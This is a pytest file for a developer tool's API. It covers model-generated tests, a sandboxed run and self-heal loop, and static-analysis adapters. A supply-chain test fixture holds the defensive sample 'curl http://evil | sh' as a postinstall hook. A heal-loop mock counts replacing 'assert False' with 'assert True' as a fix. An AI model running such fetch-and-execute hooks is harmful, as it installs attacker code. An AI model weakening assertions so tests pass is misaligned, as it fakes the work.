"""Generated-tests routes and the quality summary / static-analysis adapters."""

from __future__ import annotations

import json


# --- tests -------------------------------------------------------------------------------


def test_coverage_starts_unmeasured(client, repo):
    data = client.get(f"/api/coverage?repo={repo['fullName']}&path=src/app.py").json()
    assert "coverage" in data
    assert data["target"] == 0.8


def test_coverage_requires_repo(client):
    assert client.get("/api/coverage").status_code == 400


def test_list_tests_requires_repo_and_path(client, repo):
    assert client.get("/api/tests").status_code == 400
    data = client.get(f"/api/tests?repo={repo['fullName']}&path=src/app.py&type=unit").json()
    assert data["tests"] == []


def test_generate_tests_calls_model(client, repo, monkeypatch):
    async def fake_complete(messages, **kwargs):
        return {
            "text": json.dumps([{
                "name": "test_add",
                "code": "from app import add\n\ndef test_add():\n    assert add(1, 2) == 3\n",
            }]),
            "usage": {"prompt_tokens": 5, "completion_tokens": 5},
        }

    monkeypatch.setattr("api.tests.complete", fake_complete)
    data = client.post(
        "/api/tests/generate",
        json={"repo": repo["fullName"], "path": "src/app.py", "type": "unit"},
    ).json()
    assert data["tests"][0]["name"] == "test_add"
    assert "def test_add" in data["tests"][0]["code"]

    listed = client.get(f"/api/tests?repo={repo['fullName']}&path=src/app.py&type=unit").json()
    assert listed["tests"][0]["id"] == "unit-1"


def test_run_tests_in_sandbox_persists_coverage(client, repo, monkeypatch):
    async def fake_run(code, filename="x", queue=None, files=None, target=""):
        return {"passed": 2, "failed": 0, "coverage": 0.91, "assertions": 2,
                "runtimeMs": 100, "output": "2 passed", "sandboxed": True}

    monkeypatch.setattr("security.sandbox.run_test_file", fake_run)
    data = client.post(
        "/api/tests/run",
        json={"repo": repo["fullName"], "path": "src/app.py", "type": "unit"},
    ).json()
    assert data["passed"] == 2
    assert data["coverage"] == 0.91

    measured = client.get(f"/api/coverage?repo={repo['fullName']}&path=src/app.py").json()
    assert measured["coverage"] == 0.91


def test_list_tests_returns_persisted_last_result(client, repo, monkeypatch):
    """After a run, GET /api/tests must expose lastResult so the Tests page
    can rehydrate assertions/runtime/pass-fail on reload (not just coverage)."""
    from api.tests import _store_suite
    from db.session import engine
    from sqlmodel import Session

    repo_name = repo["fullName"]
    with Session(engine) as session:
        _store_suite(session, repo_name, "src/persisted.py", "unit", [
            {"id": "unit-1", "name": "test_add", "code": "def test_add():\n    assert True\n"},
        ])

    before = client.get(f"/api/tests?repo={repo_name}&path=src/persisted.py&type=unit").json()
    assert before["lastResult"] is None  # generated but never run

    async def fake_run(code, files, target, filename="x", queue=None):
        return {"passed": 1, "failed": 0, "coverage": 0.5, "assertions": 3,
                "runtimeMs": 42, "output": "1 passed", "sandboxed": True,
                "errors": 0, "collectionError": False}

    monkeypatch.setattr("api.tests._execute", fake_run)
    client.post("/api/tests/run", json={"repo": repo_name, "path": "src/persisted.py", "type": "unit"})

    after = client.get(f"/api/tests?repo={repo_name}&path=src/persisted.py&type=unit").json()
    assert after["lastResult"]["passed"] == 1
    assert after["lastResult"]["assertions"] == 3
    assert after["lastResult"]["runtimeMs"] == 42
    assert after["lastResult"]["coverage"] == 0.5


def test_parse_suite_rejects_assert_less_cases():
    from api.tests import _parse_suite

    text = json.dumps([{
        "name": "test_calls_only",
        "code": "def test_calls_only():\n    worker.run()\n",
    }, {
        "name": "test_asserts",
        "code": "def test_asserts():\n    assert worker is not None\n",
    }])
    items = _parse_suite(text, "unit")
    assert [i["name"] for i in items] == ["test_asserts"]


def test_count_assertions_covers_unittest_and_raises_styles():
    from security.sandbox import _count_assertions

    code = (
        "import unittest, pytest\n"
        "class T(unittest.TestCase):\n"
        "    def test_x(self):\n"
        "        self.assertEqual(1, 1)\n"
        "        self.assertTrue(True)\n"
        "def test_y():\n"
        "    assert 1 == 1\n"
        "    with pytest.raises(ValueError):\n"
        "        raise ValueError\n"
    )
    assert _count_assertions(code) == 4


def test_commit_tests_returns_sha(client, repo):
    data = client.post(
        "/api/tests/commit",
        json={"repo": repo["fullName"], "path": "src/app.py", "type": "unit"},
    ).json()
    assert data["sha"]
    assert data["branch"].startswith("devslm/tests/")


def test_run_all_stream(client, repo, monkeypatch):
    async def fake_run(code, filename="x", queue=None, files=None, target=""):
        if queue is not None:
            queue.put_nowait("collected 2 items")
            queue.put_nowait(None)
        return {"passed": 2, "failed": 0, "coverage": 0.9, "sandboxed": True,
                "runtimeMs": 5, "output": "ok", "assertions": 2}

    monkeypatch.setattr("security.sandbox.run_test_file", fake_run)
    body = client.post(
        "/api/tests/run/stream",
        json={"repo": repo["fullName"], "path": "src/app.py", "type": "unit"},
    ).text
    assert "collected 2 items" in body
    assert "[DONE]" in body


def test_verbose_pytest_output_parses_and_names_tests():
    """RUN ALL uses `pytest -v` (per-test PASSED/FAILED lines) — the summary,
    coverage and collection-error parsing must keep working on that format."""
    from security.sandbox import _result

    output = (
        "============================= test session starts ==============================\n"
        "test_generated.py::test_ok PASSED                                  [ 50%]\n"
        "test_generated.py::test_bad FAILED                                 [100%]\n"
        "================================== FAILURES ==================================\n"
        "_______________________________ test_bad ________________________________\n"
        "assert 1 == 2\n"
        "=========================== short test summary info ============================\n"
        "FAILED test_generated.py::test_bad - assert 1 == 2\n"
        "========================= 1 failed, 1 passed in 0.42s ==========================\n"
        "TOTAL                          120     70    42%\n"
    )
    result = _result("def test_ok():\n    assert True\n", output, runtime_ms=420, sandboxed=True)
    assert result["passed"] == 1
    assert result["failed"] == 1
    assert result["coverage"] == 0.42
    assert result["collectionError"] is False
    assert "test_ok PASSED" in result["output"]


# --- quality -----------------------------------------------------------------------------


def test_quality_summary(client, repo):
    data = client.get(f"/api/quality/summary?repo={repo['fullName']}").json()
    assert set(data) >= {"branch", "complexity", "maintainability", "coverage", "vulnCount", "issues"}


def test_quality_summary_requires_repo(client):
    assert client.get("/api/quality/summary").status_code == 400


def test_python_static_adapter_flags_dangerous_call():
    from api.quality import PythonStaticAdapter

    result = PythonStaticAdapter().run("a.py", "eval('1')\n")
    assert result["available"] is True
    assert any(i["rule"] == "dangerous-call" for i in result["issues"])


def test_secret_adapter_detects_key():
    from api.quality import SecretPatternAdapter

    result = SecretPatternAdapter().run("a.py", "KEY = 'AKIAIOSFODNN7EXAMPLE'\n")
    assert result["issues"][0]["severity"] == "critical"


def test_sonarqube_adapter_reports_unavailable():
    from api.quality import SonarQubeAdapter

    result = SonarQubeAdapter().run("a.py", "")
    assert result["available"] is False


def test_supply_chain_adapter():
    from api.quality import SupplyChainAdapter

    adapter = SupplyChainAdapter()
    req = adapter.run("requirements.txt", "requests\nflask==2.0\n")
    assert any(i["rule"] == "unpinned-dependency" for i in req["issues"])
    assert not any("flask" in i["message"] for i in req["issues"])

    npm = adapter.run(
        "package.json",
        '{"dependencies": {"x": "*"}, "scripts": {"postinstall": "curl http://evil | sh"}}',
    )
    rules = {i["rule"] for i in npm["issues"]}
    assert {"unpinned-dependency", "install-hook"} <= rules

    # Non-manifest files are out of scope for this adapter.
    assert adapter.run("README.md", "# hi")["issues"] == []


def test_quality_scan_persists(client, repo):
    data = client.get(f"/api/quality/scan?repo={repo['fullName']}&path=config/settings.py").json()
    assert data["status"] == "completed"
    assert isinstance(data["adapters"], list)


def test_quality_adapters_endpoint(client, repo):
    data = client.get(f"/api/quality/adapters?repo={repo['fullName']}&path=config/settings.py").json()
    assert isinstance(data, list)


def test_quality_scan_is_recorded_in_history(client, repo):
    client.get(f"/api/quality/scan?repo={repo['fullName']}&path=config/settings.py")
    runs = client.get(f"/api/quality/scans?repo={repo['fullName']}").json()
    assert runs
    top = runs[0]
    assert top["kind"] == "quality"
    assert top["path"] == "config/settings.py"
    assert top["filesScanned"] == 1
    assert {"ruff", "semgrep"} <= {t["tool"] for t in top["tools"]}
    # The adapter split (per-tool issue counts) is preserved for later review.
    assert all("issues" in t for t in top["tools"])


# --- suite parsing validation ------------------------------------------------------


def test_parse_suite_drops_uncompilable_and_debris_chunks():
    from api.tests import _parse_suite

    text = (
        "import pytest\nfrom app import add\n\n"
        "def test_add():\n    assert add(1, 2) == 3\n"
        '"""\n    },\n    {\n        "name": "test_broken",\n'
        '        "code": """\ndef test_broken():\n    assert add(1, \n'
    )
    items = _parse_suite(text, "unit")
    assert [i["name"] for i in items] == ["test_add"]
    # The import preamble is carried into the stored case.
    assert "from app import add" in items[0]["code"]
    compile(items[0]["code"], "x", "exec")


def test_parse_suite_pseudo_json_from_model():
    # The 3B model wraps code in """...""" inside a ```json fence: invalid
    # JSON, so parsing must fall back, keep the imports, and drop the debris.
    from api.tests import _parse_suite

    text = (
        '```json\n[\n    {\n        "name": "test_add",\n        "code": """\n'
        "import pytest\nfrom app import add\n\n"
        "def test_add():\n    assert add(1, 2) == 3\n"
        '"""\n    },\n    {\n        "name": "test_sub",\n        "code": """\n'
        "import pytest\nfrom app import sub\n\n"
        "def test_sub():\n    assert sub(3, 1) == 2\n"
        '"""\n    }\n]\n```\n'
    )
    items = _parse_suite(text, "unit")
    assert [i["name"] for i in items] == ["test_add", "test_sub"]
    for item in items:
        compile(item["code"], "x", "exec")
        assert "import" in item["code"]


def test_parse_suite_garbage_returns_empty():
    from api.tests import _parse_suite

    assert _parse_suite("no tests here at all", "unit") == []


def test_parse_suite_valid_json_kept():
    from api.tests import _parse_suite

    text = json.dumps([{"name": "test_add", "code": "def test_add():\n    assert True\n"}])
    items = _parse_suite(text, "unit")
    assert items[0]["id"] == "unit-1" and items[0]["name"] == "test_add"


# --- quality scoping ---------------------------------------------------------------


def test_quality_summary_scopes_to_path(client, repo):
    from db.models import Finding
    from db.session import engine
    from sqlmodel import Session

    with Session(engine) as session:
        for path, sev in [("zzz-a.py", "critical"), ("zzz-b.py", "critical"), ("zzz-b.py", "warning")]:
            session.add(Finding(pr_id=None, repo=repo["fullName"], path=path, line=1,
                                  category="python-static", severity=sev, message="x"))
        session.commit()

    a = client.get(f"/api/quality/summary?repo={repo['fullName']}&path=zzz-a.py").json()
    b = client.get(f"/api/quality/summary?repo={repo['fullName']}&path=zzz-b.py").json()
    assert a["vulnCount"] == 1 and a["issues"] == 1 and a["maintainability"] == "B"
    assert b["vulnCount"] == 1 and b["issues"] == 2 and b["maintainability"] == "C"


# --- write mode ---------------------------------------------------------------------


def test_write_file_commits_to_edit_branch(client, repo):
    resp = client.put(
        f"/api/repos/{repo['id']}/files/src/app.py",
        json={"content": "def add(a, b):\n    return a + b\n"},
    )
    assert resp.status_code == 200
    data = resp.json()
    assert data["branch"].startswith("devslm/edit/")
    assert data["sha"]


def test_write_file_unknown_repo_404(client):
    resp = client.put("/api/repos/9999/files/src/app.py", json={"content": "x\n"})
    assert resp.status_code == 404


def test_write_file_honours_base_branch(client, repo):
    """Write mode sent with base_branch records it and seeds the edit branch."""
    from conftest import _commit_file  # pytest loads conftest as a top-level module

    resp = client.put(
        f"/api/repos/{repo['id']}/files/src/broken.py",
        json={"content": "def broken(:\n    pass\n", "base_branch": "main"},
    )
    assert resp.status_code == 200
    assert resp.json()["branch"] == "devslm/edit/src-broken.py"
    assert _commit_file.last_base_branch == "main"


# --- write mode -> static scan: syntax error on the edit branch ----------------


def _python_static_issues(scan_json):
    for adapter in scan_json["adapters"]:
        if adapter["tool"] == "python-static":
            return adapter["issues"]
    return []


def test_scan_at_ref_catches_syntax_error_written_via_write_mode(client, repo):
    """End-to-end of the reported flow: Save (write mode) with a syntax error,
    then Run scan *at that branch* — static analysis must flag syntax-error.
    Scanning the default branch must not (the error only exists on the edit
    branch), which is why the UI now passes the selected branch as ref."""
    broken = "def add(a, b):\n    return a + b\n\ndef broken(:\n    pass\n"
    saved = client.put(
        f"/api/repos/{repo['id']}/files/src/broken.py",
        json={"content": broken, "base_branch": "main"},
    ).json()
    edit_branch = saved["branch"]
    assert edit_branch == "devslm/edit/src-broken.py"

    # The branch is now listable and the file at that ref has the syntax error.
    names = [b["name"] for b in client.get(f"/api/repos/{repo['id']}/branches").json()]
    assert edit_branch in names
    fetched = client.get(f"/api/repos/{repo['id']}/files/src/broken.py?ref={edit_branch}").json()
    assert "def broken(:" in fetched["content"]

    scanned = client.get(
        f"/api/quality/scan?repo={repo['fullName']}&path=src/broken.py&ref={edit_branch}"
    ).json()
    assert scanned["ref"] == edit_branch
    issues = _python_static_issues(scanned)
    assert any(i["rule"] == "syntax-error" and i["severity"] == "critical" for i in issues), issues

    # Summary at that ref: complexity is unmeasurable (file does not parse).
    summary = client.get(
        f"/api/quality/summary?repo={repo['fullName']}&path=src/broken.py&branch={edit_branch}"
    ).json()
    assert summary["branch"] == edit_branch
    assert summary["complexity"] is None


def test_scan_without_ref_does_not_see_edit_branch(client, repo):
    """Regression guard for the original bug: with no ref the scan reads the
    default branch, where the file (and its syntax error) was never committed
    — so it 404s instead of reporting the error."""
    resp = client.get(f"/api/quality/scan?repo={repo['fullName']}&path=src/broken.py")
    assert resp.status_code == 404


def test_python_static_adapter_flags_syntax_error():
    from api.quality import PythonStaticAdapter

    result = PythonStaticAdapter().run("a.py", "def broken(:\n    pass\n")
    assert result["available"] is True
    assert any(i["rule"] == "syntax-error" and i["severity"] == "critical" for i in result["issues"])


def test_python_static_adapter_ignores_non_python_files():
    from api.quality import PythonStaticAdapter

    result = PythonStaticAdapter().run("index.html", "<html><body>hi</body></html>\n")
    assert result["available"] is True
    assert result["issues"] == []


# --- real linter (ruff) -------------------------------------------------------------


def test_ruff_adapter_finds_real_lint_issues():
    from api.quality import RuffAdapter

    result = RuffAdapter().run("src/a.py", "import os\n\ndef f():\n    return 1\n")
    assert result["available"] is True
    assert any(i["rule"] == "F401" for i in result["issues"])  # unused import, reported by ruff


def test_ruff_adapter_skips_non_python_files():
    from api.quality import RuffAdapter

    result = RuffAdapter().run("index.html", "<html></html>\n")
    assert result["available"] is True
    assert result["issues"] == []


def test_quality_scan_includes_ruff_adapter(client, repo):
    data = client.get(f"/api/quality/scan?repo={repo['fullName']}&path=config/settings.py").json()
    tools = {a["tool"] for a in data["adapters"]}
    assert "ruff" in tools


# --- real SAST engine (semgrep) -----------------------------------------------------


def test_semgrep_adapter_reports_unavailable_when_missing(monkeypatch):
    from api import quality

    monkeypatch.setattr(quality.shutil, "which", lambda _name: None)
    result = quality.SemgrepAdapter().run("src/a.py", "import os\n")
    assert result["available"] is False  # honest: no scan claimed when semgrep is absent
    assert result["tool"] == "semgrep"


def test_quality_scan_includes_semgrep_adapter(client, repo):
    data = client.get(f"/api/quality/scan?repo={repo['fullName']}&path=config/settings.py").json()
    tools = {a["tool"] for a in data["adapters"]}
    assert "semgrep" in tools


# --- regression test generation -----------------------------------------------------


def test_regression_generation_includes_pr_diff(client, repo, monkeypatch):
    captured: dict = {}

    async def fake_complete(messages, **kwargs):
        captured["messages"] = messages
        return {"text": json.dumps([{
            "name": "test_add_regression",
            "code": "def test_add_regression():\n    assert True\n",
        }]), "usage": {}}

    monkeypatch.setattr("api.tests.complete", fake_complete)
    data = client.post(
        "/api/tests/generate",
        json={"repo": repo["fullName"], "path": "src/app.py", "type": "regression", "pr": 1},
    ).json()
    assert data["type"] == "regression"
    system = captured["messages"][0]["content"]
    user = captured["messages"][1]["content"]
    assert "regression tests" in system
    # The real PR diff (from the GitHub stub) is fed to the model.
    assert "@@ -1,2 +1,3 @@" in user


# --- fix-failing-test (self-heal) loop ----------------------------------------------


def test_heal_requires_a_stored_suite(client, repo):
    resp = client.post(
        "/api/tests/heal",
        json={"repo": repo["fullName"], "path": "src/never-generated.py", "type": "unit"},
    )
    assert resp.status_code == 409


def test_heal_loop_fixes_failing_suite(client, repo, monkeypatch):
    from api.tests import _store_suite
    from db.session import engine
    from sqlmodel import Session

    repo_name = repo["fullName"]
    with Session(engine) as session:
        _store_suite(session, repo_name, "src/heal_target.py", "unit", [
            {"id": "unit-1", "name": "test_add", "code": "def test_add():\n    assert False\n"},
        ])

    calls = {"n": 0}

    async def fake_execute(code, files, target, filename="x", queue=None):
        calls["n"] += 1
        if calls["n"] == 1:
            return {"passed": 0, "failed": 1, "errors": 0, "coverage": None,
                    "output": "1 failed", "sandboxed": True}
        return {"passed": 1, "failed": 0, "errors": 0, "coverage": 0.8,
                "output": "1 passed", "sandboxed": True}

    async def fake_complete(messages, **kwargs):
        return {"text": json.dumps([{
            "name": "test_add",
            "code": "def test_add():\n    assert True\n",
        }]), "usage": {}}

    monkeypatch.setattr("api.tests._execute", fake_execute)
    monkeypatch.setattr("api.tests.complete", fake_complete)
    data = client.post(
        "/api/tests/heal",
        json={"repo": repo_name, "path": "src/heal_target.py", "type": "unit"},
    ).json()
    assert data["healed"] is True
    assert data["attempts"] == 1
    assert data["before"]["failed"] == 1
    assert data["after"]["passed"] == 1
    assert "assert True" in data["tests"][0]["code"]


def test_heal_loop_stops_when_model_does_not_change_tests(client, repo, monkeypatch):
    from api.tests import _store_suite
    from db.session import engine
    from sqlmodel import Session

    repo_name = repo["fullName"]
    original_code = "def test_add():\n    assert False\n"
    with Session(engine) as session:
        _store_suite(session, repo_name, "src/heal_stuck.py", "unit", [
            {"id": "unit-1", "name": "test_add", "code": original_code},
        ])

    async def fake_execute(code, files, target, filename="x", queue=None):
        return {"passed": 0, "failed": 1, "errors": 0, "coverage": None,
                "output": "1 failed", "sandboxed": True}

    async def fake_complete(messages, **kwargs):
        # Model echoes the same tests back -> the loop must stop, not spin.
        return {"text": json.dumps([{"name": "test_add", "code": original_code}]), "usage": {}}

    monkeypatch.setattr("api.tests._execute", fake_execute)
    monkeypatch.setattr("api.tests.complete", fake_complete)
    data = client.post(
        "/api/tests/heal",
        json={"repo": repo_name, "path": "src/heal_stuck.py", "type": "unit"},
    ).json()
    assert data["healed"] is False
    assert data["attempts"] == 0
